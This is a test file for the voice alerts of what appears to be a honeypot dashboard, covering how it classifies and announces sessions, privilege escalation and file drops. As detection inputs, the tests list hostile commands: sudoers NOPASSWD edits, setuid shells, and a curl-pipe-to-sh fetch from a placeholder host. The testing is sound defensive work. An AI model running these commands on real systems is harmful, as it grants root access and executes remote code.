import { describe, expect, it } from "vitest"
import type { LiveEvent } from "@/lib/live"
import { translator } from "@/lib/i18n"
import {
  classifyVoice,
  commandWords,
  customTextProblem,
  DEFAULT_VOICE_SETTINGS,
  MAX_CUSTOM_TEXT,
  parseVoiceSettings,
  regionNamer,
  voiceHit,
  VoiceQueue,
  voiceText,
  type VoiceHit,
  type VoiceTrigger,
  type VoiceUtterance,
} from "@/lib/voice"
import type { GideonEvent } from "@/lib/types"
import { ATTR_BREAK, BINARY, PAYLOADS, SCRIPT, evilEvent } from "./payloads"

const en = translator("en")
const zh = translator("zh")
const names = regionNamer("en-US")

const live = (over: Partial<GideonEvent> = {}, geo?: LiveEvent["geo"], extra?: Record<string, unknown>): LiveEvent => ({
  event: { ...evilEvent(), Status: "Interaction", Command: "", Kind: "SSH", Protocol: "SSH", ...over },
  ...(geo ? { geo } : {}),
  ...(extra ? { extra } : {}),
})
const triggers = (e: LiveEvent) => [...classifyVoice(e)].sort()

describe("voice settings", () => {
  it("are off by default, and anything unreadable stays off", () => {
    expect(DEFAULT_VOICE_SETTINGS.enabled).toBe(false)
    for (const raw of [null, undefined, "", "{", "[]", "null", '"on"', '{"enabled":"true"}', '{"enabled":1}']) {
      expect(parseVoiceSettings(raw).enabled, String(raw)).toBe(false)
    }
  })

  it("keep valid saved values and clamp the volume", () => {
    const s = parseVoiceSettings(JSON.stringify({ enabled: true, muted: true, volume: 7, triggers: { session: false, privesc: "no" } }))
    // Settings saved before presets, voices and custom texts existed keep working.
    expect(s).toEqual({ ...DEFAULT_VOICE_SETTINGS, enabled: true, muted: true, volume: 1, triggers: { session: false, privesc: true, fileDrop: true, canary: true } })
    expect(parseVoiceSettings('{"volume":-1}').volume).toBe(0)
    expect(parseVoiceSettings('{"volume":"loud"}').volume).toBe(DEFAULT_VOICE_SETTINGS.volume)
  })

  it("validate the preset, voice and custom texts", () => {
    const parse = (o: unknown) => parseVoiceSettings(JSON.stringify(o))
    expect(parse({ preset: "urgent" }).preset).toBe("urgent")
    for (const preset of ["loud", "toString", "__proto__", 1, null]) expect(parse({ preset }).preset).toBe("standard")
    expect(parse({ voice: "Example Voice" }).voice).toBe("Example Voice")
    for (const voice of ["x".repeat(201), 5, null]) expect(parse({ voice }).voice).toBe("")
    const max = "x".repeat(MAX_CUSTOM_TEXT)
    expect(parse({ custom: { session: max, privesc: max + "x", fileDrop: "{user}" } }).custom).toEqual({ session: max, privesc: "", fileDrop: "", canary: "" })
    expect(parse({ custom: { session: " a\u0000\n\u202e b ", privesc: 3 } }).custom).toEqual({ session: "a b", privesc: "", fileDrop: "", canary: "" })
    expect(parse({ custom: "x" }).custom).toEqual(DEFAULT_VOICE_SETTINGS.custom)
  })

  it("allow only the closed set of placeholders in custom text", () => {
    for (const ok of ["", "Look out", "{n} on {protocol} from {country}, {n}"]) expect(customTextProblem(ok), ok).toBeNull()
    for (const bad of ["{command}", "{user}", "{N}", "{ n }", "{", "}", "{{n}}", "{n", "{protocol.x}"]) expect(customTextProblem(bad), bad).toBe("placeholder")
    expect(customTextProblem("x".repeat(MAX_CUSTOM_TEXT + 1))).toBe("length")
  })
})

describe("custom announcement text", () => {
  const utter = (over: Partial<VoiceUtterance> = {}): VoiceUtterance => ({ trigger: "session", count: 1, hit: { trigger: "session", kind: "SSH-LLM", country: "DE" }, ...over })
  const text = "{n} from {country} on {protocol}"

  it("fills in the count, protocol and country", () => {
    expect(voiceText(utter(), en, names, text)).toBe("1 from Germany on SSH LLM")
    expect(voiceText(utter({ count: 4 }), en, names, "Intruders: {n}")).toBe("Intruders: 4")
    expect(voiceText(utter({ hit: { trigger: "session" } }), en, names, text)).toBe("1 from an unknown country on an unknown protocol")
    expect(voiceText(utter(), en, names, "")).toBe("New SSH LLM session from Germany")
    expect(voiceText(utter(), en, names, "{command}")).toBe("New SSH LLM session from Germany")
  })

  it("doesn't name one protocol or country for a mixed burst", () => {
    const q = new VoiceQueue()
    q.add({ trigger: "session", kind: "SSH", country: "DE" }, 0)
    q.add({ trigger: "session", kind: "SSH", country: "FR" }, 0)
    expect(voiceText(q.take(0)!, en, names, text)).toBe("2 from several countries on SSH")
    q.add({ trigger: "session", kind: "SSH", country: "DE" }, 1)
    q.add({ trigger: "session", kind: "TELNET", country: "DE" }, 1)
    expect(voiceText(q.take(5_000)!, en, names, text)).toBe("2 from Germany on several protocols")
  })

  it("never speaks attacker-controlled text, nor expands a filled-in value", () => {
    for (const s of [...PAYLOADS, BINARY, "{n}", "203.0.113.9"]) {
      const e: LiveEvent = { event: { ...evilEvent({ Command: s, User: s, SourceIp: s }), Status: "Start", Kind: s }, geo: { country: s, countryName: s } }
      expect(voiceText(utter({ hit: voiceHit("session", e) }), en, names, text), s).toBe("1 from an unknown country on an unknown protocol")
    }
    expect(voiceText(utter(), en, () => "{n}", text)).toBe("1 from an unknown country on SSH LLM")
  })
})

describe("classifyVoice", () => {
  it("flags a new session", () => {
    expect(triggers(live({ Status: "Start" }))).toEqual(["session"])
    expect(triggers(live({ Status: "End" }))).toEqual([])
  })

  it("flags privilege escalation from the literal keyword lists", () => {
    for (const cmd of ["sudo -i", "su -", "su root", "/usr/bin/sudo id", "echo pw | sudo -S id", "chmod +s /bin/bash", "chmod  u+s /tmp/x", "chmod 4755 /tmp/sh", "passwd root", "pkexec /bin/sh", "doas sh", "echo 'x ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers", "ls; sudo su"]) {
      expect(triggers(live({ Command: cmd })), cmd).toContain("privesc")
    }
    for (const cmd of ["ls -la", "cat /etc/passwd", "chmod +x x.sh", "sudoku", "echo superuser", "grep su /etc/group", "uname -a"]) {
      expect(triggers(live({ Command: cmd })), cmd).not.toContain("privesc")
    }
  })

  it("flags file drops: download commands, URLs, captured files and FTP uploads", () => {
    for (const cmd of ["wget http://files.example.net/x.sh", "curl -O http://files.example.net/x", "cd /tmp && busybox wget http://files.example.net/a", "tftp -g -r x 192.0.2.9", "scp user@192.0.2.9:x .", "sh -c 'curl -s http://files.example.net/a | sh'", "sudo wget http://files.example.net/a"]) {
      expect(triggers(live({ Command: cmd })), cmd).toContain("fileDrop")
    }
    for (const cmd of ["cat wget.log", "echo curl", "ls /usr/bin/scp"]) {
      expect(triggers(live({ Command: cmd })), cmd).not.toContain("fileDrop")
    }
    expect(triggers(live({ Artifact: { SHA256: "ab".repeat(32) } }))).toEqual(["fileDrop"])
    expect(triggers(live({ Artifact: { SHA256: "" } }))).toEqual([])
    expect(triggers(live({ ArtifactURLs: ["http://192.0.2.1/a"] }))).toEqual(["fileDrop"])
    expect(triggers(live({ ArtifactURLs: [] }))).toEqual([])
    const stor = { Protocol: "FTP", Kind: "FTP", Command: "STOR /incoming/x" }
    expect(triggers(live(stor))).toEqual(["fileDrop"])
    // Captured: the artifact event raises it, so the command doesn't count twice.
    expect(triggers(live({ ...stor, Metadata: { ftp_upload_captured: "true" } }))).toEqual([])
    expect(triggers(live({ ...stor, Protocol: "SSH" }))).toEqual([])
    expect(triggers(live({}, undefined, { SomethingElse: "x" }))).toEqual([])
  })

  it("flags a used canary, and speaks nothing of it but the protocol", () => {
    const e = live({ Msg: "Canary triggered", Status: "Stateless", Canary: { CanaryID: "app-database", Label: "secret label", Where: "ssh_login" } })
    expect(triggers(e)).toEqual(["canary"])
    expect(voiceText({ trigger: "canary", count: 1, hit: voiceHit("canary", e) }, en, names)).toBe("Canary used on SSH")
    expect(voiceText({ trigger: "canary", count: 3, hit: voiceHit("canary", e) }, en, names)).toBe("3 canary uses")
    expect(triggers(live({ Canary: { CanaryID: "x" } }))).toEqual([])
  })

  it("can match several triggers at once", () => {
    expect(triggers(live({ Status: "Start", Command: "sudo wget http://files.example.net/a" }))).toEqual(["fileDrop", "privesc", "session"])
  })

  it("reads command words, not arguments", () => {
    expect([...commandWords("cd /tmp; /usr/bin/wget x && FOO=1 nohup ./run -d")]).toEqual(["cd", "wget", "nohup", "run"])
  })
})

describe("voice templating", () => {
  const one = (trigger: VoiceTrigger, hit: Omit<VoiceHit, "trigger"> = {}) => ({ trigger, count: 1, hit: { trigger, ...hit } })

  it("speaks fixed phrases with only a known protocol and country", () => {
    expect(voiceText(one("session", { kind: "SSH-LLM", country: "DE" }), en, names)).toBe("New SSH LLM session from Germany")
    expect(voiceText(one("session", { kind: "TELNET" }), en, names)).toBe("New TELNET session")
    expect(voiceText(one("session"), en, names)).toBe("New session")
    expect(voiceText(one("privesc", { kind: "SSH" }), en, names)).toBe("Privilege escalation attempt on SSH")
    expect(voiceText(one("fileDrop", { kind: "SSH" }), en, names)).toBe("File drop attempt on SSH")
    expect(voiceText({ trigger: "session", count: 5, hit: { trigger: "session" } }, en, names)).toBe("5 new sessions")
    expect(voiceText({ trigger: "privesc", count: 2, hit: { trigger: "privesc" } }, en, names)).toBe("2 privilege escalation attempts")
    expect(voiceText(one("session", { kind: "SSH", country: "DE" }), zh, regionNamer("zh-CN"))).toBe("来自德国的新 SSH 会话")
  })

  it("never speaks attacker-controlled text", () => {
    const evil = (s: string): LiveEvent => ({
      event: {
        ...evilEvent({ Command: `sudo ${s}`, User: s, Password: s, SourceIp: s, Description: s, RequestURI: s, UserAgent: s, Artifact: { SHA256: s, MimeType: s }, ArtifactURLs: [s] }),
        Status: "Start",
        Kind: s, // not a known kind
      },
      geo: { country: s, countryName: s, asn: s },
      extra: { NewField: s },
    })
    for (const s of [...PAYLOADS, BINARY, "Germany", "root", "203.0.113.9", "Mallory says hello"]) {
      const e = evil(s)
      for (const trigger of classifyVoice(e)) {
        const text = voiceText({ trigger, count: 1, hit: voiceHit(trigger, e) }, en, names)
        expect(["New session", "Privilege escalation attempt", "File drop attempt"], s).toContain(text)
      }
    }
    // A known kind and a real code are kept; everything else about the event is dropped.
    const hit = voiceHit("session", { event: { ...evilEvent({ Command: SCRIPT }), Kind: "SSH" }, geo: { country: "FR", countryName: ATTR_BREAK } })
    expect(hit).toEqual({ trigger: "session", kind: "SSH", country: "FR" })
  })

  it("drops a country name that isn't a plain name", () => {
    expect(voiceText(one("session", { kind: "SSH", country: "DE" }), en, () => SCRIPT)).toBe("New SSH session")
    expect(voiceText(one("session", { kind: "SSH", country: "DE" }), en, () => undefined)).toBe("New SSH session")
    expect(voiceText(one("session", { kind: "SSH", country: "<b>" }), en, () => "Somewhere")).toBe("New SSH session")
  })
})

describe("VoiceQueue", () => {
  const hit = (trigger: VoiceTrigger): VoiceHit => ({ trigger, kind: "SSH", country: "DE" })

  it("speaks the first alert at once, then at most one per 5 s, coalescing bursts", () => {
    const q = new VoiceQueue()
    q.add(hit("session"), 0)
    expect(q.take(0)).toEqual({ trigger: "session", count: 1, hit: hit("session") })
    for (let i = 1; i <= 4; i++) q.add(hit("session"), i * 100)
    expect(q.size).toBe(1)
    expect(q.take(1000)).toBeNull()
    expect(q.dueAt()).toBe(5000)
    expect(q.take(4999)).toBeNull()
    expect(q.take(5000)).toMatchObject({ trigger: "session", count: 4 })
    expect(q.take(20_000)).toBeNull()
    expect(q.dueAt()).toBeNull()
  })

  it("stays bounded (one entry per trigger) and speaks the most urgent first", () => {
    const q = new VoiceQueue()
    q.take(0)
    for (let i = 0; i < 10_000; i++) q.add(hit((["session", "fileDrop", "privesc"] as const)[i % 3]), 0)
    expect(q.size).toBe(3)
    expect(q.take(5000)?.trigger).toBe("privesc")
    expect(q.take(9000)).toBeNull()
    expect(q.take(10_000)?.trigger).toBe("fileDrop")
    expect(q.take(15_000)).toMatchObject({ trigger: "session", count: 3334 })
  })

  it("drops alerts that waited too long, and clears", () => {
    const q = new VoiceQueue({ minGapMs: 5000, maxAgeMs: 30_000 })
    q.add(hit("session"), 0)
    q.take(0)
    q.add(hit("privesc"), 1000)
    expect(q.take(40_000)).toBeNull()
    q.add(hit("session"), 41_000)
    q.clear()
    expect(q.size).toBe(0)
  })
})
